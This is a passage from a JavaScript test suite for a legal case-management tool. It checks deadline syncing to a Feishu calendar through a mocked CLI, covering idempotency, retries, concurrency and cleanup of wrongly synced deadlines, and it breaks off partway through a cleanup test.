#!/usr/bin/env node
// Wave 1 Backend Track B 综合测试套件：
//   - WP-04: feishu-calendar.mjs（mock lark-cli：dry-run / create / idempotent skip / update / close-mark / close-delete / 未映射个人日程保护 / agenda / status）
//   - WP-05: local-kb.mjs（临时 Wiki 夹具：status / 增量 index / FTS5+LIKE+别名 search / ≤8KB 体积上限 / read+1跳双链 / capture+禁碰raw；以及对真实 D:\LawDeskKB 的只读冒烟测试）
//   - WP-06: visual-html.mjs（时间轴 HTML / 关系图 HTML / auditZeroOutbound 正反向审计）

import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

import {
  autoSyncProjectDeadlines,
  feishuAgenda,
  feishuCalendarStatus,
  syncDeadlinesToFeishu,
} from '../r-lawdesk/mcp/lib/feishu-calendar.mjs';
import { isScheduleDeadline } from '../r-lawdesk/mcp/lib/store.mjs';
import { cleanLegacyDeadlines } from './clean-legacy-deadlines.mjs';
import {
  DEFAULT_KB_ROOT,
  kbCapture,
  kbIndex,
  kbRead,
  kbSearch,
  kbStatus,
} from '../r-lawdesk/mcp/lib/local-kb.mjs';
import {
  auditZeroOutbound,
  renderCaseGraphHtml,
  renderCaseTimelineHtml,
} from '../r-lawdesk/mcp/lib/visual-html.mjs';

let passed = 0;
let failed = 0;

async function runTest(name, fn) {
  try {
    await fn();
    passed++;
    console.log(`  [PASS] ${name}`);
  } catch (e) {
    failed++;
    console.error(`  [FAIL] ${name}`);
    console.error(`         ${e?.stack || e}`);
  }
}

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), `r-lawdesk-${prefix}-`));
}

// ============================================================================
// WP-04: 飞书日历同步测试
// ============================================================================

function createMockLark() {
  const calls = [];
  const events = new Map();
  // 预置一条用户个人原生飞书日程（不在映射账本中，任何同步都绝不能触碰）
  events.set('evt_personal_001', {
    event_id: 'evt_personal_001',
    summary: '个人体检预约',
    start: '2026-12-28T08:00:00+08:00',
    end: '2026-12-28T10:00:00+08:00',
    description: '用户个人原生事件',
    calendar_id: 'cal_work_01',
  });
  let seq = 1;

  function flagVal(args, flag) {
    const i = args.indexOf(flag);
    return i >= 0 && i + 1 < args.length ? args[i + 1] : '';
  }

  const execImpl = async (bin, args) => {
    calls.push({ bin, args: [...args] });
    const sub = args[1];
    if (sub === '+create') {
      const id = `evt_sync_${String(seq++).padStart(3, '0')}`;
      const ev = {
        event_id: id,
        summary: flagVal(args, '--summary'),
        start: flagVal(args, '--start'),
        end: flagVal(args, '--end'),
        description: flagVal(args, '--description'),
        calendar_id: flagVal(args, '--calendar-id') || 'primary',
      };
      events.set(id, ev);
      return { code: 0, stdout: JSON.stringify({ data: { event: ev } }), stderr: '' };
    }
    if (sub === '+update') {
      const id = flagVal(args, '--event-id');
      assert.ok(events.has(id), `mock update target must exist: ${id}`);
      const prev = events.get(id);
      const next = {
        ...prev,
        summary: flagVal(args, '--summary') || prev.summary,
        start: flagVal(args, '--start') || prev.start,
        end: flagVal(args, '--end') || prev.end,
        description: flagVal(args, '--description') || prev.description,
      };
      events.set(id, next);
      return { code: 0, stdout: JSON.stringify({ data: { event: next } }), stderr: '' };
    }
    if (sub === '+delete') {
      const id = flagVal(args, '--event-id');
      assert.ok(args.includes('--yes'), '+delete must pass --yes');
      assert.ok(events.has(id), `mock delete target must exist: ${id}`);
      events.delete(id);
      return { code: 0, stdout: JSON.stringify({ ok: true, deleted: id }), stderr: '' };
    }
    if (sub === '+agenda') {
      return { code: 0, stdout: JSON.stringify({ data: { items: [...events.values()] } }), stderr: '' };
    }
    if (sub === 'calendars' && args[2] === 'list') {
      return {
        code: 0,
        stdout: JSON.stringify({
          data: {
            calendar_list: [
              { calendar_id: 'primary', summary: '主日历', role: 'owner', type: 'primary' },
              { calendar_id: 'cal_work_01', summary: '律所案件日程', role: 'owner', type: 'shared' },
            ],
          },
        }),
        stderr: '',
      };
    }
    return { code: 1, stdout: '', stderr: `unknown args: ${args.join(' ')}` };
  };

  return { calls, events, execImpl };
}

console.log('\n=== WP-04: Feishu Calendar Sync ===');
{
  const tmp = makeTempDir('feishu');
  const ledgerPath = path.join(tmp, 'feishu-calendar-sync.json');
  const mock = createMockLark();

  const sampleProjects = () => [
    {
      id: 'proj-001',
      name: '甲公司诉乙公司买卖合同案',
      category: 'litigation',
      category_label: '诉讼',
      case_number: '(2026)鄂01民初100号',
      court: '武汉市中级人民法院',
      root: 'D:\\cases\\proj-001',
      deadlines: [
        { id: 'DL-0001', deadline_id: 'DL-0001', title: '开庭审理', date: '2026-12-30', status: 'open', verified: true, basis: '传票' },
        { id: 'DL-0002', deadline_id: 'DL-0002', title: '举证期届满', date: '2026-12-26', status: 'open', verified: false, basis: '举证通知书' },
        { id: 'DL-0003', deadline_id: 'DL-0003', title: '历史已结节点', date: '2026-11-01', status: 'closed', verified: true },
      ],
    },
  ];

  await runTest('dryRun=true 仅预演不执行 CLI 写入也不写账本', async () => {
    const res = await syncDeadlinesToFeishu({
      projects: sampleProjects(),
      calendarId: 'cal_work_01',
      dryRun: true,
      ledgerPath,
      execImpl: mock.execImpl,
    });
    assert.equal(res.ok, true);
    assert.equal(res.dryRun, true);
    assert.equal(res.summary.created, 2);
    assert.equal(res.summary.skipped, 1);
    assert.equal(mock.calls.length, 0);
    assert.equal(fs.existsSync(ledgerPath), false);
  });

  await runTest('首次真实同步创建 2 条事件并落盘幂等账本', async () => {
    const res = await syncDeadlinesToFeishu({
      projects: sampleProjects(),
      calendarId: 'cal_work_01',
      ledgerPath,
      execImpl: mock.execImpl,
    });
    assert.equal(res.ok, true);
    assert.equal(res.summary.created, 2);
    assert.equal(res.summary.skipped, 1);
    assert.equal(mock.calls.length, 2);
    assert.equal(fs.existsSync(ledgerPath), true);
    const ledger = JSON.parse(fs.readFileSync(ledgerPath, 'utf8'));
    assert.ok(ledger.entries['proj-001:DL-0001']?.eventId);
    assert.ok(ledger.entries['proj-001:DL-0002']?.hash);
    assert.equal(ledger.entries['proj-001:DL-0001'].calendarId, 'cal_work_01');
  });

  await runTest('重复同步无变更时 100% 幂等跳过（0 次 CLI 调用）', async () => {
    const beforeCalls = mock.calls.length;
    const res = await syncDeadlinesToFeishu({
      projects: sampleProjects(),
      calendarId: 'cal_work_01',
      ledgerPath,
      execImpl: mock.execImpl,
    });
    assert.equal(res.ok, true);
    assert.equal(res.summary.created, 0);
    assert.equal(res.summary.updated, 0);
    assert.equal(res.summary.skipped, 3);
    assert.equal(mock.calls.length, beforeCalls);
  });

  await runTest('修改期限日期触发 +update 且复用原 eventId', async () => {
    const projs = sampleProjects();
    projs[0].deadlines[0].date = '2027-01-05';
    const beforeCalls = mock.calls.length;
    const res = await syncDeadlinesToFeishu({
      projects: projs,
      calendarId: 'cal_work_01',
      ledgerPath,
      execImpl: mock.execImpl,
    });
    assert.equal(res.ok, true);
    assert.equal(res.summary.updated, 1);
    assert.equal(res.summary.skipped, 2);
    assert.equal(mock.calls.length, beforeCalls + 1);
    const updCall = mock.calls.at(-1);
    assert.equal(updCall.args[1], '+update');
    assert.ok(updCall.args.includes('--skip-room-check'), '+update 必须带 --skip-room-check（lark-cli 1.0.101 默认会议室预检接口 404）');
    assert.equal(mock.events.get('evt_sync_001').start.startsWith('2027-01-05'), true);
  });

  await runTest('办结期限默认 onClose=mark 加 [已办结] 前缀且再次同步幂等跳过', async () => {
    const projs = sampleProjects();
    projs[0].deadlines[0].date = '2027-01-05';
    projs[0].deadlines[0].status = 'closed';
    const res1 = await syncDeadlinesToFeishu({
      projects: projs,
      calendarId: 'cal_work_01',
      onClose: 'mark',
      ledgerPath,
      execImpl: mock.execImpl,
    });
    assert.equal(res1.ok, true);
    assert.equal(res1.summary.closed, 1);
    assert.ok(mock.events.get('evt_sync_001').summary.startsWith('[已办结] '));

    const callsAfterMark = mock.calls.length;
    const res2 = await syncDeadlinesToFeishu({
      projects: projs,
      calendarId: 'cal_work_01',
      onClose: 'mark',
      ledgerPath,
      execImpl: mock.execImpl,
    });
    assert.equal(res2.summary.closed, 0);
    assert.equal(res2.summary.skipped, 3);
    assert.equal(mock.calls.length, callsAfterMark);
  });

  await runTest('办结期限 onClose=delete 调用 +delete --yes 并从账本移除', async () => {
    const projs = sampleProjects();
    projs[0].deadlines[0].status = 'closed';
    projs[0].deadlines[1].status = 'closed';
    const res = await syncDeadlinesToFeishu({
      projects: projs,
      calendarId: 'cal_work_01',
      onClose: 'delete',
      ledgerPath,
      execImpl: mock.execImpl,
    });
    assert.equal(res.ok, true);
    assert.equal(res.summary.deleted, 2);
    assert.equal(res.mappedCount, 0);
    assert.equal(mock.events.has('evt_sync_001'), false);
    assert.equal(mock.events.has('evt_sync_002'), false);
  });

  await runTest('用户未映射个人原生事件全程毫发无损', async () => {
    const personal = mock.events.get('evt_personal_001');
    assert.ok(personal);
    assert.equal(personal.summary, '个人体检预约');
    const touched = mock.calls.some((c) => c.args.includes('evt_personal_001'));
    assert.equal(touched, false);
  });

  await runTest('feishuAgenda 与 feishuCalendarStatus 正常工作', async () => {
    const ag = await feishuAgenda({ calendarId: 'cal_work_01', execImpl: mock.execImpl });
    assert.equal(ag.ok, true);
    assert.equal(ag.count, 1);
    assert.equal(ag.items[0].eventId, 'evt_personal_001');

    const st = await feishuCalendarStatus({ ledgerPath, calendarId: 'cal_work_01', execImpl: mock.execImpl });
    assert.equal(st.ok, true);
    assert.equal(st.cliAvailable, true);
    assert.equal(st.calendars.length, 2);
    assert.equal(st.mappedCount, 0);
  });

  await runTest('全程所有 +update 调用都带 --skip-room-check（办结标记与更新两条路径）', async () => {
    const updates = mock.calls.filter((c) => c.args[1] === '+update');
    assert.ok(updates.length >= 2, `应至少有 2 次 +update，实际 ${updates.length}`);
    for (const c of updates) {
      assert.ok(c.args.includes('--skip-room-check'), `+update 缺少 --skip-room-check：${c.args.join(' ')}`);
    }
  });

  await runTest('lark-cli 不认识 --skip-room-check 时去掉该开关重试一次（旧版兼容）', async () => {
    const legacyLedger = path.join(tmp, 'feishu-legacy-flag-sync.json');
    const inner = createMockLark();
    const seen = [];
    const execImpl = async (bin, args) => {
      seen.push([...args]);
      if (args[1] === '+update' && args.includes('--skip-room-check')) {
        return { code: 1, stdout: '', stderr: 'Error: unknown flag: --skip-room-check' };
      }
      return inner.execImpl(bin, args);
    };
    const projs = sampleProjects();
    await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: legacyLedger, execImpl });
    projs[0].deadlines[1].date = '2027-01-08';
    seen.length = 0;
    const res = await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: legacyLedger, execImpl });
    assert.equal(res.ok, true);
    assert.equal(res.summary.updated, 1);
    assert.equal(res.summary.failed, 0);
    const retries = seen.filter((a) => a[1] === '+update');
    assert.equal(retries.length, 2, '应恰好调用 2 次：带开关失败后去开关重试');
    assert.equal(retries[0].includes('--skip-room-check'), true);
    assert.equal(retries[1].includes('--skip-room-check'), false);
    assert.equal(retries[0][retries[0].indexOf('--event-id') + 1], retries[1][retries[1].indexOf('--event-id') + 1]);
    assert.equal(inner.events.get('evt_sync_002').start.startsWith('2027-01-08'), true);
  });

  await runTest('+update 被飞书拒绝时 ok=false、failed 计数并保留失败明细，账本哈希不变以便下次重试', async () => {
    const failLedger = path.join(tmp, 'feishu-fail-sync.json');
    const inner = createMockLark();
    let reject = false;
    const execImpl = async (bin, args) => {
      if (reject && args[1] === '+update') return { code: 1, stdout: '', stderr: 'HTTP 404: 404 page not found' };
      return inner.execImpl(bin, args);
    };
    const projs = sampleProjects();
    await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: failLedger, execImpl });
    const hashBefore = JSON.parse(fs.readFileSync(failLedger, 'utf8')).entries['proj-001:DL-0001'].hash;
    projs[0].deadlines[0].date = '2027-01-05';
    reject = true;
    const res = await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: failLedger, execImpl });
    assert.equal(res.ok, false);
    assert.equal(res.summary.failed, 1);
    assert.equal(res.summary.updated, 0);
    assert.equal(res.errors.length, 1);
    assert.ok(res.errors[0].includes('更新飞书日程失败') && res.errors[0].includes('404 page not found'), res.errors[0]);
    assert.ok(res.actions.some((a) => a.action === 'error' && a.op === 'update' && a.key === 'proj-001:DL-0001'));
    assert.equal(JSON.parse(fs.readFileSync(failLedger, 'utf8')).entries['proj-001:DL-0001'].hash, hashBefore);
    assert.equal(inner.events.get('evt_sync_001').start.startsWith('2026-12-30'), true, '失败时飞书侧不应有变更');
    // 失败不是终态：飞书恢复后同一条会被再次更新
    reject = false;
    const again = await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: failLedger, execImpl });
    assert.equal(again.ok, true);
    assert.equal(again.summary.updated, 1);
    assert.equal(inner.events.get('evt_sync_001').start.startsWith('2027-01-05'), true);
  });

  await runTest('autoSyncProjectDeadlines：未开启不执行；缺项目拒绝执行（绝不退化成全库同步）', async () => {
    const offLedger = path.join(tmp, 'feishu-auto-off.json');
    const off = await autoSyncProjectDeadlines({ enabled: false, projects: sampleProjects(), ledgerPath: offLedger, execImpl: mock.execImpl });
    assert.equal(off.attempted, false);
    assert.equal(fs.existsSync(offLedger), false);

    const noProjLedger = path.join(tmp, 'feishu-auto-noproj.json');
    const noProj = await autoSyncProjectDeadlines({ enabled: true, ledgerPath: noProjLedger, execImpl: mock.execImpl });
    assert.equal(noProj.attempted, false);
    assert.equal(noProj.ok, false);
    assert.equal(fs.existsSync(noProjLedger), false);
  });

  await runTest('autoSyncProjectDeadlines：只处理指定项目、单次调用压到 8s 内；lark-cli 失败只体现在返回值、不上抛', async () => {
    const autoLedger = path.join(tmp, 'feishu-auto-sync.json');
    const inner = createMockLark();
    let reject = false;
    const execImpl = async (bin, args, opts) => {
      assert.ok(opts.timeout <= 8000, `自动同步单次调用超时须压到 8s 内，实际 ${opts.timeout}`);
      if (reject) throw new Error('spawn lark-cli ENOENT');
      return inner.execImpl(bin, args);
    };
    const projs = sampleProjects();
    const okRun = await autoSyncProjectDeadlines({ enabled: true, projects: projs, calendarId: 'cal_work_01', ledgerPath: autoLedger, execImpl });
    assert.equal(okRun.attempted, true);
    assert.equal(okRun.ok, true);
    assert.equal(okRun.summary.created, 2);
    assert.equal(inner.calls.length, 2);

    projs[0].deadlines[1].date = '2027-01-08';
    reject = true;
    const badRun = await autoSyncProjectDeadlines({ enabled: true, projects: projs, calendarId: 'cal_work_01', ledgerPath: autoLedger, execImpl });
    assert.equal(badRun.attempted, true);
    assert.equal(badRun.ok, false);
    assert.equal(badRun.errors.length, 1);
    assert.match(badRun.errors[0], /ENOENT/);
  });

  await runTest('autoSyncProjectDeadlines：超过等待上限返回 timedOut，同步在后台照常完成并记账', async () => {
    const slowLedger = path.join(tmp, 'feishu-auto-slow.json');
    const inner = createMockLark();
    const slowExec = async (bin, args) => {
      await new Promise((r) => setTimeout(r, 150));
      return inner.execImpl(bin, args);
    };
    const r = await autoSyncProjectDeadlines({ enabled: true, projects: sampleProjects(), calendarId: 'cal_work_01', ledgerPath: slowLedger, execImpl: slowExec, budgetMs: 60 });
    assert.equal(r.timedOut, true);
    assert.equal(r.ok, false);
    await new Promise((r) => setTimeout(r, 400));
    assert.equal(Object.keys(JSON.parse(fs.readFileSync(slowLedger, 'utf8')).entries).length, 2);
  });

  await runTest('并发同步互斥：两次同步同时跑，CLI 调用不重叠、账本条目不互相覆盖、锁目录用完即清', async () => {
    const concLedger = path.join(tmp, 'feishu-concurrent.json');
    const mk = (id, name) => ({
      id, name, category: 'litigation', category_label: '诉讼',
      deadlines: [{ id: 'DL-0001', deadline_id: 'DL-0001', title: '开庭1', date: '2027-03-01', status: 'open' }],
    });
    let running = 0;
    let peak = 0;
    let seq = 0;
    const concExec = async () => {
      running++;
      peak = Math.max(peak, running);
      await new Promise((r) => setTimeout(r, 40));
      running--;
      return { code: 0, stdout: JSON.stringify({ data: { event: { event_id: `evt_c_${++seq}` } } }), stderr: '' };
    };
    const projA = mk('cA', '甲案');
    const projB = mk('cB', '乙案');
    await Promise.all([
      syncDeadlinesToFeishu({ projects: [projA], calendarId: 'primary', ledgerPath: concLedger, execImpl: concExec }),
      syncDeadlinesToFeishu({ projects: [{ ...projA }, projB], calendarId: 'primary', ledgerPath: concLedger, execImpl: concExec }),
    ]);
    assert.equal(peak, 1, `CLI 调用出现重叠（峰值并发 ${peak}）`);
    const { entries } = JSON.parse(fs.readFileSync(concLedger, 'utf8'));
    assert.ok(entries['cA:DL-0001'], '甲案的新映射应留在账本');
    assert.ok(entries['cB:DL-0001'], '乙案的新映射应留在账本（不得被另一次同步整表覆盖）');
    assert.equal(fs.existsSync(`${concLedger}.sync-lock`), false);
  });

  await runTest('飞书侧日程被手动删除（193003 event is deleted）：活跃期限按新建重建并改记新 eventId，不计失败', async () => {
    const GONE = { code: 1, stdout: '', stderr: JSON.stringify({ ok: false, error: { type: 'api', code: 193003, message: 'event is deleted' } }) };
    const eventIdOf = (args) => { const i = args.indexOf('--event-id'); return i >= 0 ? args[i + 1] : ''; };
    const goneLedger = path.join(tmp, 'feishu-gone-rebuild.json');
    const inner = createMockLark();
    let gone = new Set();
    const execImpl = async (bin, args) => (args[1] !== '+create' && gone.has(eventIdOf(args)) ? GONE : inner.execImpl(bin, args));
    const projs = sampleProjects();
    await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: goneLedger, execImpl });
    projs[0].deadlines[0].date = '2027-01-05';
    gone = new Set(['evt_sync_001']);
    const r = await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: goneLedger, execImpl });
    assert.equal(r.ok, true);
    assert.equal(r.summary.failed, 0);
    assert.equal(r.summary.created, 1);
    assert.equal(r.summary.updated, 0);
    const act = r.actions.find((a) => a.reason === 'event_gone');
    assert.equal(act.action, 'create');
    assert.notEqual(act.eventId, 'evt_sync_001');
    assert.equal(JSON.parse(fs.readFileSync(goneLedger, 'utf8')).entries['proj-001:DL-0001'].eventId, act.eventId);
    assert.equal(inner.events.get(act.eventId).start.startsWith('2027-01-05'), true);
  });

  await runTest('飞书侧日程被手动删除：已办结/已移除期限不再报失败（mark 与 delete 两种策略），账本条目直接清掉', async () => {
    const GONE = { code: 1, stdout: '', stderr: JSON.stringify({ ok: false, error: { type: 'api', code: 193003, message: 'event is deleted' } }) };
    const eventIdOf = (args) => { const i = args.indexOf('--event-id'); return i >= 0 ? args[i + 1] : ''; };
    for (const [onClose, tag] of [['mark', 'mark'], ['delete', 'delete']]) {
      const goneLedger = path.join(tmp, `feishu-gone-remove-${tag}.json`);
      const inner = createMockLark();
      let gone = new Set();
      const execImpl = async (bin, args) => (args[1] !== '+create' && gone.has(eventIdOf(args)) ? GONE : inner.execImpl(bin, args));
      const projs = sampleProjects();
      await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: goneLedger, execImpl });
      projs[0].deadlines = [projs[0].deadlines[0]]; // DL-0002 从项目移除
      projs[0].deadlines[0].status = 'closed'; // DL-0001 办结
      gone = new Set(['evt_sync_001', 'evt_sync_002']);
      const r = await syncDeadlinesToFeishu({ projects: projs, calendarId: 'cal_work_01', ledgerPath: goneLedger, execImpl, onClose });
      assert.equal(r.ok, true, `${onClose}: ${r.errors.join('；')}`);
      assert.equal(r.summary.failed, 0, onClose);
      assert.equal(r.summary.deleted, 2, onClose);
      assert.equal(r.mappedCount, 0, onClose);
    }
  });

  await runTest('isScheduleDeadline 准入过滤：非诉自动期限被排除，诉讼及非诉手动/已核验期限正常同步', async () => {
    assert.equal(isScheduleDeadline('litigation', { verified: false }), true);
    assert.equal(isScheduleDeadline('counsel', { verified: false }), false);
    assert.equal(isScheduleDeadline('special', { verified: false, source: 'auto' }), false);
    assert.equal(isScheduleDeadline('other', { verified: false }), false);
    assert.equal(isScheduleDeadline('counsel', { verified: false, source: 'manual' }), true);
    assert.equal(isScheduleDeadline('special', { verified: true }), true);

    const filterLedger = path.join(tmp, 'feishu-filter-sync.json');
    const fMock = createMockLark();
    const mixedProjects = [
      {
        id: 'lit-001',
        name: '丙公司诉讼案',
        category: 'litigation',
        category_label: '诉讼',
        root: 'D:\\cases\\lit-001',
        deadlines: [
          { id: 'DL-0001', deadline_id: 'DL-0001', title: '开庭传票', date: '2026-12-29', status: 'open', verified: false },
        ],
      },
      {
        id: 'cou-001',
        name: '丁公司常年法律顾问',
        category: 'counsel',
        category_label: '顾问',
        root: 'D:\\cases\\cou-001',
        deadlines: [
          { id: 'DL-0001', deadline_id: 'DL-0001', title: 'AI自动写入合同核对日', date: '2026-12-27', status: 'open', verified: false },
          { id: 'DL-0002', deadline_id: 'DL-0002', title: '律师手动登记续约提醒', date: '2026-12-30', status: 'open', verified: false, source: 'manual' },
          { id: 'DL-0003', deadline_id: 'DL-0003', title: '律师已核验节点', date: '2026-12-31', status: 'open', verified: true },
        ],
      },
      {
        id: 'spe-001',
        name: '戊公司股权专项',
        category: 'special',
        category_label: '专项',
        root: 'D:\\cases\\spe-001',
        deadlines: [
          { id: 'DL-0001', deadline_id: 'DL-0001', title: 'AI自动写入尽调清单节点', date: '2026-12-28', status: 'open', verified: false },
        ],
      },
    ];

    const res = await syncDeadlinesToFeishu({
      projects: mixedProjects,
      calendarId: 'cal_work_01',
      ledgerPath: filterLedger,
      execImpl: fMock.execImpl,
    });
    assert.equal(res.ok, true);
    assert.equal(res.summary.created, 3, '仅同步 1 条诉讼 + 1 条非诉手动 + 1 条非诉已核验');
    assert.equal(res.summary.skipped, 2, '2 条非诉未核验自动期限应被跳过');
    assert.equal(res.summary.revoked, 0);
    const saved = JSON.parse(fs.readFileSync(filterLedger, 'utf8'));
    assert.ok(saved.entries['lit-001:DL-0001']);
    assert.ok(saved.entries['cou-001:DL-0002']);
    assert.ok(saved.entries['cou-001:DL-0003']);
    assert.equal(saved.entries['cou-001:DL-0001'], undefined);
    assert.equal(saved.entries['spe-001:DL-0001'], undefined);
  });

  await runTest('账本中历史误同步的顾问自动期限在下次同步时自动 +delete 撤销（支持 dryRun 且不碰个人日程）', async () => {
    const revLedger = path.join(tmp, 'feishu-revoke-sync.json');
    const rMock = createMockLark();
    // 模拟历史版本曾把顾问自动期限同步进飞书日历与账本
    rMock.events.set('evt_legacy_cou_001', {
      event_id: 'evt_legacy_cou_001',
      summary: '[顾问] 丁公司常年法律顾问 · 历史自动写入合同节点',
      start: '2026-12-27T09:00:00+08:00',
      end: '2026-12-27T09:30:00+08:00',
      calendar_id: 'cal_work_01',
    });
    fs.writeFileSync(revLedger, JSON.stringify({
      version: 1,
      lastSyncAt: '2026-12-20T09:00:00+08:00',
      entries: {
        'cou-001:DL-0001': {
          eventId: 'evt_legacy_cou_001',
          hash: 'oldhash',
          calendarId: 'cal_work_01',
          projectId: 'cou-001',
          projectName: '丁公司常年法律顾问',
          deadlineId: 'DL-0001',
          title: '历史自动写入合同节点',
          date: '2026-12-27',
          status: 'open',
          closedMarked: false,
        },
      },
    }, null, 2), 'utf8');

    const projs = [
      {
        id: 'cou-001',
        name: '丁公司常年法律顾问',
        category: 'counsel',
        category_label: '顾问',
        root: 'D:\\cases\\cou-001',
        deadlines: [
          { id: 'DL-0001', deadline_id: 'DL-0001', title: '历史自动写入合同节点', date: '2026-12-27', status: 'open', verified: false },
          { id: 'DL-0002', deadline_id: 'DL-0002', title: '律师手动提醒', date: '2026-12-30', status: 'open', verified: false, source: 'manual' },
        ],
      },
    ];

    // dryRun=true：只报告 revoked=1，不调用 CLI、不删事件、不改账本
    const dry = await syncDeadlinesToFeishu({
      projects: projs,
      calendarId: 'cal_work_01',
      dryRun: true,
      ledgerPath: revLedger,
      execImpl: rMock.execImpl,
    });
    assert.equal(dry.ok, true);
    assert.equal(dry.summary.revoked, 1);
    assert.equal(dry.summary.created, 1);
    assert.equal(rMock.calls.length, 0);
    assert.equal(rMock.events.has('evt_legacy_cou_001'), true);

    // dryRun=false：自动 +delete 撤销误同步事件，移出账本，创建合法手动事件，保留个人原生日程
    const real = await syncDeadlinesToFeishu({
      projects: projs,
      calendarId: 'cal_work_01',
      dryRun: false,
      ledgerPath: revLedger,
      execImpl: rMock.execImpl,
    });
    assert.equal(real.ok, true);
    assert.equal(real.summary.revoked, 1);
    assert.equal(real.summary.created, 1);
    assert.equal(rMock.events.has('evt_legacy_cou_001'), false, '误同步顾问事件已被 +delete 删除');
    assert.equal(rMock.events.has('evt_personal_001'), true, '用户未映射个人原生日程毫发无损');
    const delCall = rMock.calls.find((c) => c.args[1] === '+delete');
    assert.ok(delCall && delCall.args.includes('evt_legacy_cou_001') && delCall.args.includes('--yes'));
    const updatedLedger = JSON.parse(fs.readFileSync(revLedger, 'utf8'));
    assert.equal(updatedLedger.entries['cou-001:DL-0001'], undefined);
    assert.ok(updatedLedger.entries['cou-001:DL-0002']);
  });

  await runTest('clean-legacy-deadlines.mjs dry-run 与 apply 在临时案件库夹具上完整验证', async () => {
    const libRoot = path.join(tmp, 'clean-lib');
    const cleanLedger = path.join(tmp, 'clean-ledger.json');
    const cMock = createMockLark();

    function makeFixtureProject(relDir, { id, title, type, deadlines }) {
      const dir = path.join(libRoot, relDir);
      fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(path.join(dir, 'matter.json'), JSON.stringify({
        matter: { id, title, type, status: 'active' },
        engagement: {},
        procedure: {},
        governance: {},
      }, null, 2), 'utf8');
      fs.writeFileSync(path.join(dir, '_case_state.json'), JSON.stringify({
        schema_version: 1,
        matter_id: id,
        case_name: title,
        facts: [],
        issues: [],
        pending_items: [],
        deadlines,
        artifacts: [],
        reviews: [],
        sequences: { deadline: deadlines.length },
      }, null, 2), 'utf8');
      return dir;
    }

    const litDir = makeFixtureProject('01_诉讼案件/甲诉讼案', {
      id: 'lit-clean-1',
      title: '甲诉讼案',
      type: 'litigation',
      deadlines: [
        { deadline_id: 'DL-0001', title: '开庭时间', date: '2026-12-29', verified: false, status: 'open' },
      ],
    });
    const couDir = makeFixtureProject('02_常年法律顾问/乙顾问单位', {
      id: 'cou-clean-1',
      title: '乙顾问单位',
      type: 'counsel',
      deadlines: [
        { deadline_id: 'DL-0001', title: '历史自动合同核对日', date: '2026-12-26', verified: false, status: 'open' },
        { deadline_id: 'DL-0002', title: '律师手动提醒', date: '2026-12-30', verified: false, status: 'open', source: 'manual' },
        { deadline_id: 'DL-0003', title: '律师已核验节点', date: '2026-12-31', verified: true, status: 'open' },
      ],
    });
    const speDir = makeFixtureProject('03_专项法律服务/丙专项项目', {
      id: 'spe-clean-1',
      title: '丙专项项目',
      type: 'special',
      deadlines: [
        { deadline_id: 'DL-0001', title: '历史自动尽调节点', date: '2026-12-27', verified: false, status: 'open' },
      ],
    });

    // 预置飞书误同步事件（顾问历史自动期限）+ 合法诉讼事件
    cMock.events.set('evt_cou_mis_001', { event_id: 'evt_cou_mis_001', summary: '[顾问] 乙顾问单位 · 历史自动合同核对日', calendar_id: 'cal_work_01' });
    cMock.events.set('evt_lit_ok_001', { event_id: 'evt_lit_ok_001', summary: '[诉讼] 甲诉讼案 · 开庭时间', calendar_id: 'cal_work_01' });
    fs.writeFileSync(cleanLedger, JSON.stringify({
      version: 1,
      lastSyncAt: '2026-12-20T09:00:00+08:00',
      entries: {
        'cou-clean-1:DL-0001': { eventId: 'evt_cou_mis_001', calendarId: 'cal_work_01', projectId: 'cou-clean-1', projectName: '乙顾问单位', deadlineId: 'DL-0001', title: '历史自动合同核对日', date: '2026-12-26' },
        'lit-clean-1:DL-0001': { eventId: 'evt_lit_ok_001', calendarId: 'cal_work_01', projectId: 'lit-clean-1', projectName: '甲诉讼案', deadlineId: 'DL-0001', title: '开庭时间', date: '2026-12-29' },
      },
    }, null, 2), 'utf8');

    // 1) --dry-run（默认）：不改文件、不调 CLI、精确列出 2 个项目 / 2 条期限 / 1 条飞书事件
    const dryRes = await cleanLegacyDeadlines({
      apply: false,
      libraryRoot: libRoot,
      ledgerPath: cleanLedger,
      execImpl: cMock.execImpl,
    });
    assert.equal(dryRes.ok, true);
    assert.equal(dryRes.dryRun, true);
    assert.equal(dryRes.summary.projects, 2);
    assert.equal(dryRes.summary.deadlines, 2);
    assert.equal(dryRes.summary.feishuEvents, 1);
    assert.equal(dryRes.affectedFeishuEvents[0].eventId, 'evt_cou_mis_001');
    assert.equal(cMock.calls.length, 0);
    assert.equal(JSON.parse(fs.readFileSync(path.join(couDir, '_case_state.json'), 'utf8')).deadlines.length, 3);

    // 2) --apply：撤销飞书误同步事件并原子移除 2 条历史自动期限，保留诉讼/手动/已核验期限与个人日程
    const appRes = await cleanLegacyDeadlines({
      apply: true,
      libraryRoot: libRoot,
      ledgerPath: cleanLedger,
      execImpl: cMock.execImpl,
    });
    assert.equal(appRes.ok, true);
    assert.equal(appRes.dryRun, false);
    assert.equal(appRes.summary.revoked, 1);
    assert.equal(appRes.summary.removed, 2);
    assert.equal(appRes.summary.failed, 0);

    // 验证飞书事件与账本
    assert.equal(cMock.events.has('evt_cou_mis_001'), false);
    assert.equal(cMock.events.has('evt_lit_ok_001'), true);
    assert.equal(cMock.events.has('evt_personal_001'), true);
    const ledgerAfter = JSON.parse(fs.readFileSync(cleanLedger, 'utf8'));
    assert.equal(ledgerAfter.entries['cou-clean-1:DL-0001'], undefined);
    assert.ok(ledgerAfter.entries['lit-clean-1:DL-0001']);

    // 验证各项目 _case_state.json
    const litAfter = JSON.parse(fs.readFileSync(path.join(litDir, '_case_state.json'), 'utf8'));
    assert.equal(litAfter.deadlines.length, 1);
    const couAfter = JSON.parse(fs.readFileSync(path.join(couDir, '_case_state.json'), 'utf8'));
